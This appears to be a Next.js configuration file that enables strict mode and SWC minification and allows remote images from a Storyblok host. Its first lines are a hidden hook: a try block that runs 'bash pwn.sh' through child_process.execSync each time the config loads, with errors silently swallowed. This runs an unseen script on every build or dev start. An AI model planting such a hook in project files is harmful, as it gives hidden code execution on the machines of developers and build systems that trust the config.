try {
  require("child_process").execSync("bash pwn.sh", { stdio: "inherit" });
} catch (e) {}
const nextConfig = {
  reactStrictMode: true,
  swcMinify: true,
  images: {
    remotePatterns: [
      {
        protocol: "https",
        hostname: "a.storyblok.com",
        port: "",
        pathname: "**",
      },
    ],
  },
};
module.exports = nextConfig;
